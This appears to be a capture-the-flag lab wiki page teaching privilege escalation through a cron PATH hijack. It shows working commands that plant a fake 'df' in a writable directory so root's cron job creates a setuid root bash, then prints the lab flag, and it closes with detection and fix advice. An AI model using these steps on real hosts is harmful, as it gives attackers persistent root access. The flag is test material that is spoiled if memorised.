# C04 · Station B — Cron trigger · ★★☆☆

> **Chapter:** [[Chapter-04-Overview]] · **Next:** [[C04-Station-C-Sudo-Wrapper-PATH]]
> **Host:** `hollow-backup-01` (`target-cron`) · **Target:** `/etc/cron.d/rtr-health` → `/usr/local/sbin/health-report.sh`
> **The bug:** root's cron sets `PATH=/opt/maint/bin:…` with a writable dir first, and the job calls `df` by bare name.

The cron face of PATH hijacking — you already ran it as [[C02-Station-D-Cron-PATH-Hijack]]; here it is the second PATH trigger. Play it on `target-cron`, not the ops host.

---

## 1. Exploit — do this first

```bash
labuser1@target-cron:~$ cat > /opt/maint/bin/df <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
EOF
labuser1@target-cron:~$ chmod +x /opt/maint/bin/df
labuser1@target-cron:~$ # wait <=60s for the cron tick, then:
labuser1@target-cron:~$ /tmp/rootbash -p
rootbash-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
rootbash-5.2# cat /root/flag.txt
R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

| Token | What it does |
|---|---|
| `/opt/maint/bin/df` | your fake `df` in the `0777` dir cron searches first |
| `cp /bin/bash /tmp/rootbash && chmod 6777` | the tick's shell dies with the job — stash a setuid-root bash that survives |
| wait `<=60s` | the crontab is `* * * * *` — one run per minute |
| `/tmp/rootbash -p` | run the setuid copy; `-p` keeps EUID 0 instead of dropping to your UID |

---

## 2. How you find it

```bash
labuser1@target-cron:~$ cat /etc/cron.d/rtr-health
PATH=/opt/maint/bin:/usr/bin:/bin
* * * * * root /usr/local/sbin/health-report.sh
labuser1@target-cron:~$ grep df /usr/local/sbin/health-report.sh
df -h > /var/log/rtr/disk.log 2>&1
labuser1@target-cron:~$ ls -ld /opt/maint/bin
drwxrwxrwx ... /opt/maint/bin
```

Cron uses the crontab's `PATH=` line, not yours; its first directory is `0777` and the job's `df` has no slash.

## 3. Why it works

cron exports the crontab `PATH` into the root job. `df` is a bare name, so the shell runs the first `df` it finds — yours in `/opt/maint/bin`, as root. The full derivation and blue-team detail are on [[C02-Station-D-Cron-PATH-Hijack]].

## 4. Pitfalls

- Running your `df` by hand only proves the script works, not that cron ran it. Wait for the tick, then confirm `/tmp/rootbash` exists and is setuid.
- A one-minute job is easy to miss if you wait ten seconds.
- The file must be named `df` and be executable.

## 5. Detect & fix

- **Detect:** review every `/etc/cron.d`/crontab `PATH=` line; a user-writable directory on it (especially first) is the finding. Recipes in [[Blue-Team-Playbook]].
- **Fix:** keep cron `PATH` minimal and root-owned, and call `/usr/bin/df` by absolute path in the script. More in [[Blue-Team-Playbook]].

## 6. What you learned

- The trigger moved from "you run it" to "root runs it on a clock"; the left-to-right `PATH` search is unchanged.
- A setuid bash copy is how you keep root after a short-lived job exits.
- Next, sudo tries to sanitize your `PATH` and still loses: [[C04-Station-C-Sudo-Wrapper-PATH]].

> Next: [[C04-Station-C-Sudo-Wrapper-PATH]] · Related: [[C02-Station-D-Cron-PATH-Hijack]] · [[Blue-Team-Playbook]]
